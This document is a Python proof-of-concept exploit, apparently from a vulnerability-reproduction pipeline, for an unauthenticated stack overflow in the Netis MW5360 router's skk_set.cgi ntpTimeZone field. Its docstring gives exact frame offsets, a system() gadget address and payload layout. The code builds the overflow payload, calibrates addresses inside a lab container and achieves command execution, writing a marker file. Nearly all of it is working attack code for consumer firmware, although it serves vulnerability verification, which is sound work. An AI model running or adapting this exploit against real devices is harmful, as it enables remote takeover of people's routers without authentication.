"""VULN-mw5360-72-rce-loopsettbl-ntptimezone — Netis Systems MW5360 V1.0.1.7563
unauthenticated skk_set.cgi time_set=1 `ntpTimeZone` stack-buffer overflow
(CWE-121) -> controlled $ra/$fp -> system() command execution (CWE-94).

Strengthens VULN-mw5360-41 (the crash-only DoS entry of the same decode
overflow, CVSS 7.5) to a working control-flow-hijack RCE.  The decoded
payload is written to loop_setTbl's 0x100-byte stack buffer at $fp+0x40;
a 407-byte payload reaches the saved $fp ($fp+0x1d0) and saved $ra
($fp+0x1d4).  The saved $fp is pointed into the SysV shared MIB segment
where loop_setTbl's own type-16 branch just strcpy'd the decoded payload,
so the `jal system()` gadget reads the attacker command from that shared
MIB slot instead of the stack.

Path (netis.cgi.mips, MIPS32-LE, base 0x400000):

  POST /cgi-bin/skk_set.cgi   (flags=1 CGI entry; default MIB -> reachable
                               without any Cookie, login_flag=0)
    -> skk_set 0x419790 -> loop_setTbl 0x41552c (time_set=1 path)
       frame 0x1d8: sw ra,0x1d4(sp); sw fp,0x1d0(sp); sw s0,0x1cc(sp)
       buffer B = $fp+0x40 (0x100, memset at 0x415550)
       record ntpTimeZone (table 0x43d5d8; record +0x2c type=0x10,
       +0x30 MIB offset 0x11f0):
         0x41602c jal Base64decode($fp+0x40, value)  ; no length argument
         0x416064 jal strcpy(pMib + 0x11f0, $fp+0x40)
         0x4164e8 j   loop continuation
       epilogue 0x416520: move sp,fp; lw ra,0x1d4(sp); lw fp,0x1d0(sp);
       lw s0,0x1cc(sp); addiu sp,sp,0x1d8; jr ra (0x416534)

  Frame geometry relative to B = $fp+0x40:
    B+0x000 .. B+0x0ff   the 0x100-byte buffer
    B+0x18c              saved $s0   ($fp+0x1cc)
    B+0x190              saved $fp   ($fp+0x1d0)
    B+0x194              saved $ra   ($fp+0x1d4)
    B+0x198              params arg slot $fp+0x1d8 (must stay intact)
    B+0x1a0              table arg slot  $fp+0x1e0 (0x43d5d8)
    B+0x1a4              pMib arg slot   $fp+0x1e4 (0x2b480000, SysV shm)
  A decoded payload of exactly 0x197 (407) bytes puts Base64decode's
  trailing NUL at B+0x197 = the top byte of the 4-byte saved $ra word,
  so saved $ra = 0x0041xxxx without touching the arg slots above.
  The 3 low bytes of saved $ra are 0x38 0x02 0x41 -> 0x00410238.

  Gadget used (inside netis.cgi .text):
    0x410238 addiu $t8,$fp,0xa0
    0x41023c move  $a0,$t8
    0x410240 jal   0x429ca0    ; system@plt
  Setting saved $fp = DEST - 0xa0 makes $a0 = DEST, where DEST =
  pMib + MIB_OFF is the shared-MIB slot that the same request's type-16
  branch just strcpy'd the decoded payload to.  The payload starts with
  the command string, so DEST holds exactly the command + NUL.

Checks in this PoC (all must hold for PASS):
  1. baseline: GET /login.html -> 200;
  2. unauthenticated context: skk_get routerState login_flag=0;
  3. lab: container publishing the port is found; marker absent before;
  4. control: ntpTimeZone=base64("UTC+8") -> HTTP 200 ["SUCCESS"] and the
     marker file stays absent;
  5. calibration: same-shape payload with saved $ra = 0x416534 (epilogue
     `jr $ra` self loop) and saved $fp = 0x11111111 spins the CGI; its
     stack holds the signature -> B, its arg slot holds pMib, and the
     shared MIB at pMib + MIB_OFF holds the decoded MARK payload
     (calibration of the strcpy destination);
  6. exploit: same-length request with saved $fp = DEST-0xa0, saved
     $ra = 0x410238 runs system(cmd) -> marker file == REPRO_NONCE;
  7. after exploit: the exploited CGI is gone; boa still serves
     /login.html 200.

Usage:
    python3 poc/vuln-mw5360-72-rce-loopsettbl-ntptimezone.py --target http://127.0.0.1:56655
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-72-rce-loopsettbl-ntptimezone.py --target 127.0.0.1 --port 56655
"""
import argparse
import base64
import http.client
import os
import re
import struct
import subprocess
import sys
import threading
import time
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
PWN_FILE = "/tmp/mw5360_v72_pwn"

PLEN = 0x197        # 407 decoded bytes: NUL terminator lands at B+0x197
FP_SLOT = 0x190     # B+0x190 = saved $fp ($fp+0x1d0)
RA_SLOT = 0x194     # B+0x194 = saved $ra ($fp+0x1d4); 4th byte = decode NUL
PMIB_SLOT = 0x1A4   # B+0x1a4 = arg slot a3 ($fp+0x1e4) = pMib shared segment
GADGET = 0x410238   # addiu $t8,$fp,0xa0 ; move $a0,$t8 ; jal system@plt (0x429ca0)
LOOP = 0x416534     # `jr $ra` at the loop_setTbl epilogue: self-loop calibration
MARK = b"MARKERMARKERMARK"
# signature at B+0x190: saved $fp (0x11111111) | saved $ra (0x416534, top byte 0)
SIG = b"\x11\x11\x11\x11" + b"\x34\x65\x41\x00"
STACK_SPAN = 0x800000   # 8 MiB guest stack mapping under qemu-mipsel-static
SHM_SPAN = 0xB000       # SysV shared MIB mapping size (0x2b480000-0x2b48b000)


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    """Return (status, body_text); never raises; no proxy; adds X-Repro-Nonce."""
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: docker container that publishes `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if (":%d->" % port) in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=25)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def find_spinning_cgi(container):
    """PIDs of /qemu-mipsel-static ./skk_set.cgi processes (ours only)."""
    rc, out = dexe(container,
                   'for p in /proc/[0-9]*; do c=$(cat $p/cmdline 2>/dev/null | '
                   'tr "\\0" " "); case "$c" in *skk_set.cgi*) echo "$p $c";; esac; done')
    pids = []
    for line in out.splitlines():
        parts = line.split()
        if len(parts) > 1 and parts[1] == "/qemu-mipsel-static" and \
                parts[0].startswith("/proc/") and "skk_set.cgi" in line:
            pids.append(parts[0].split("/")[-1])
    return pids


def read_guest_stack(container, pid):
    """Read the 8 MiB guest stack mapping of `pid`; return (base, bytes)."""
    rc, maps = dexe(container, "cat /proc/%s/maps" % pid)
    base = None
    for line in maps.splitlines():
        parts = line.split()
        if len(parts) == 5 and parts[1].startswith("rw") and "-" in parts[0]:
            a, b = parts[0].split("-")
            try:
                if int(b, 16) - int(a, 16) == STACK_SPAN:
                    base = int(a, 16)
                    break
            except ValueError:
                pass
    if base is None:
        return None, b""
    r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "dd",
                        "if=/proc/%s/mem" % pid, "bs=4096",
                        "skip=%d" % (base // 4096), "count=%d" % (STACK_SPAN // 4096)],
                       capture_output=True, timeout=40)
    return base, r.stdout or b""


def read_guest_mem(container, pid, addr, size):
    """Read `size` bytes at guest address `addr` from /proc/pid/mem."""
    base = addr & ~0xFFF
    count = (addr - base + size + 0xFFF) // 0x1000 + 1
    r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "dd",
                        "if=/proc/%s/mem" % pid, "bs=4096",
                        "skip=%d" % (base // 4096), "count=%d" % count],
                       capture_output=True, timeout=40)
    out = r.stdout or b""
    return out[addr - base:addr - base + size]


def build_cal_payload():
    """Calibration: saved $ra = jr $ra (self loop), saved $fp = 0x11111111."""
    b = bytearray(b"A" * PLEN)
    b[0:len(MARK)] = MARK
    b[FP_SLOT:FP_SLOT + 4] = (0x11111111).to_bytes(4, "little")
    # 3 low bytes only: Base64decode's trailing NUL at B+0x197 completes the word
    b[RA_SLOT:RA_SLOT + 3] = LOOP.to_bytes(4, "little")[:3]
    return bytes(b)


def build_exploit_payload(dest, cmd):
    """Exploit: saved $fp = dest-0xa0 (gadget a0 = dest), saved $ra = GADGET.

    The decoded payload starts with the command string, so the type-16
    branch's strcpy puts exactly `cmd` at the shared-MIB slot `dest`.
    """
    b = bytearray(b"A" * PLEN)
    c = cmd.encode()
    if len(c) >= FP_SLOT:
        raise ValueError("command too long")
    b[0:len(c)] = c
    b[len(c)] = 0
    b[FP_SLOT:FP_SLOT + 4] = (dest - 0xA0).to_bytes(4, "little")
    b[RA_SLOT:RA_SLOT + 3] = GADGET.to_bytes(4, "little")[:3]
    return bytes(b)


def form_params(payload_b64):
    """Request parameters; identical shape for control, calibration, exploit.

    ntpServIp is deliberately absent: that record's strcpy writes 8 bytes
    into the MIB region right next to the ntpTimeZone destination and would
    clobber the command string in the shared MIB.
    """
    return urllib.parse.urlencode({
        "mode_name": "skk_set",
        "time_set": "1",
        "app": "sys_time",
        "wl_link": "0",
        "ntpEnabled": "1",
        "ntpTimeZone": payload_b64,
        "CountryStr": "RU",
    }).encode()


def form_body(payload):
    """POST body; identical length for calibration and exploit payloads."""
    return form_params(base64.b64encode(payload).decode())


def send_raw(host, port, body, nonce_val):
    """Fire the skk_set POST over http.client (blocking; call in a thread).

    Same header set as the calibration request: Content-Type + X-Repro-Nonce;
    http.client adds Host and Content-Length only.
    """
    def go():
        try:
            c = http.client.HTTPConnection(host, port, timeout=60)
            c.request("POST", SKKSET, body=body,
                      headers={"Content-Type": "application/x-www-form-urlencoded",
                               "X-Repro-Nonce": nonce_val})
            r = c.getresponse()
            print("[info] %s response: HTTP %s body=%r" % (
                SKKSET, r.status, r.read()[:120]))
        except Exception as e:
            print("[info] request ended: %s" % e)
    t = threading.Thread(target=go, daemon=True)
    t.start()
    return t


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    nonce_val = nonce()
    print("target=%s port=%d nonce=%s" % (host, port, nonce_val or "<none>"))

    checks = Checks()
    try:
        # 1 — baseline
        st, body = http_request(base + "/login.html")
        checks.add("baseline: GET /login.html -> 200", st == 200, "HTTP %s" % st)

        # unauth context (default MIB: login_flag=0, no Cookie is sent anywhere)
        st, body = http_request(base + STATE_QUERY)
        m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
        lf = m.group(1) if m else "?"
        checks.add("unauthenticated context: skk_get routerState login_flag=0 "
                   "(no Cookie sent)", st == 200 and lf == "0",
                   "HTTP %s login_flag=%s" % (st, lf))

        # 2 — lab container + clean marker
        cont, msg = find_container(port)
        checks.add("lab: container publishing the port is found", cont is not None,
                   "%s (%s)" % (cont, msg))
        if cont is None:
            finish("UNVERIFIED", "cannot find the lab container for port %d -- this PoC "
                   "needs the docker exec observation channel to read the guest stack" % port)
        rc, out = dexe(cont, "test -e %s && echo EXIST || echo ABSENT" % PWN_FILE)
        checks.add("baseline: marker file %s absent before the trigger" % PWN_FILE,
                   "EXIST" not in out, "probe=%r" % out[-80:])

        # 3 — control: benign timezone behaves normally
        ctl_body = form_params(base64.b64encode(b"UTC+8").decode())
        st, body = http_request(
            base + SKKSET, method="POST", data=ctl_body,
            headers={"Content-Type": "application/x-www-form-urlencoded"})
        checks.add('control: POST skk_set.cgi time_set=1 ntpTimeZone=base64("UTC+8") '
                   '-> 200 ["SUCCESS"]', st == 200 and '"SUCCESS"' in body,
                   "HTTP %s body=%r" % (st, body[:80]))
        rc, out = dexe(cont, "test -e %s && echo EXIST || echo ABSENT" % PWN_FILE)
        checks.add("control: benign timezone leaves the marker file absent",
                   "EXIST" not in out, "probe=%r" % out[-80:])

        # 4 — calibration request (same body length + same header set as the exploit)
        cmd = "echo %s > %s; kill -9 $PPID" % (nonce_val, PWN_FILE)
        cal = build_cal_payload()
        exp_len = len(form_body(build_exploit_payload(0x2B4811F0, cmd)))
        if len(form_body(cal)) != exp_len:
            finish("FAIL", "calibration body length %d != exploit %d" %
                   (len(form_body(cal)), exp_len))
        print("[info] body length=%d (calibration == exploit)" % exp_len)

        send_raw(host, port, form_body(cal), nonce_val)

        B = None
        hung_pid = None
        pMib = None
        mib_off = None
        deadline = time.time() + 15.0
        while time.time() < deadline and B is None:
            for pid in find_spinning_cgi(cont):
                sbase, dump = read_guest_stack(cont, pid)
                if not dump:
                    continue
                idx = dump.find(SIG)
                if idx >= 0:
                    B = sbase + idx - FP_SLOT
                    hung_pid = pid
                    pMib = struct.unpack_from("<I", dump, idx - FP_SLOT + PMIB_SLOT)[0]
                    break
            if B is None:
                time.sleep(0.15)
        checks.add("calibration: spinning skk_set.cgi stack contains the signature; "
                   "B measured", B is not None,
                   ("B=0x%x pid=%s pMib=0x%x" % (B, hung_pid, pMib)) if B is not None else
                   "no signature in stack")

        # 5 — calibration of the strcpy destination: the shared MIB at pMib
        #     must hold the calibration payload that the type-16 branch copied
        if B is not None and pMib:
            shm = read_guest_mem(cont, hung_pid, pMib, SHM_SPAN)
            mib_off = shm.find(MARK)
            checks.add("calibration: shared MIB at pMib holds the ntpTimeZone strcpy "
                       "payload (dest offset measured)", mib_off >= 0,
                       ("pMib=0x%x MIB_OFF=0x%x" % (pMib, mib_off)) if mib_off >= 0 else
                       "MARK not found in %d-byte MIB segment" % SHM_SPAN)
        if hung_pid is not None:
            dexe(cont, "kill -9 %s 2>/dev/null; true" % hung_pid)
        if B is None:
            finish("FAIL", "calibration failed: no spinning skk_set.cgi stack with the signature")
        if mib_off is None or mib_off < 0:
            finish("FAIL", "calibration failed: ntpTimeZone strcpy destination not found in MIB")

        # lab-only cleanup: the killed calibration CGI leaves /tmp/lock_all.lock,
        # which would make the next skk_set.cgi request return ["LOCK"].
        dexe(cont, "rm -f /tmp/lock_all.lock; true")

        # 6 — exploit request
        dest = pMib + mib_off
        exp = build_exploit_payload(dest, cmd)
        body_exp = form_body(exp)
        if len(body_exp) != len(form_body(cal)):
            finish("FAIL", "body length mismatch: exploit=%d calibration=%d" %
                   (len(body_exp), len(form_body(cal))))
        print("[info] exploit body length=%d dest=0x%x saved_fp=0x%x" % (
            len(body_exp), dest, dest - 0xA0))
        send_raw(host, port, body_exp, nonce_val)

        got = ""
        deadline = time.time() + 25.0
        while time.time() < deadline:
            rc, out = dexe(cont, "cat %s 2>/dev/null; echo RC=$?" % PWN_FILE)
            if "RC=0" in out:
                got = out.split("RC=")[0].strip()
                break
            time.sleep(0.15)
        checks.add("exploit: controlled $ra -> gadget jal system -> marker file written",
                   got == nonce_val, "marker=%r expected=%r" % (got[:80], nonce_val))

        # 7 — CGI ended (killed via $PPID); boa still serving
        left = find_spinning_cgi(cont)
        checks.add("exploit: exploited skk_set.cgi process is gone (killed via $PPID)",
                   len(left) == 0, "remaining=%r" % (left,))
        st, _ = http_request(base + "/login.html")
        checks.add("after exploit: boa still serving /login.html -> 200", st == 200,
                   "HTTP %s" % st)

        if not checks.all_ok:
            bad = [i["name"] for i in checks.items if not i["ok"]]
            finish("FAIL", "failed checks: %s" % "; ".join(bad)[:300])

        finish("PASS",
               "unauthenticated POST skk_set.cgi time_set=1 ntpTimeZone=base64(407B) "
               "overflowed loop_setTbl()'s 0x100 stack buffer at $fp+0x40; saved $ra/$fp "
               "overwritten ($ra=0x410238 gadget: addiu t8,fp,0xa0; move a0,t8; jal "
               "system@0x429ca0), saved $fp=0x%x -> a0=0x%x = pMib+0x%x where the same "
               "type-16 strcpy put the decoded payload; %s == REPRO_NONCE (B=0x%x, "
               "NUL at B+0x197 completes saved $ra)" % (
                   dest - 0xA0, dest, mib_off, PWN_FILE, B))
    except SystemExit:
        raise
    except Exception:
        traceback.print_exc()
        finish("FAIL", "exception: %s" % traceback.format_exc(limit=1).replace("\n", " ")[:200])


if __name__ == "__main__":
    main()
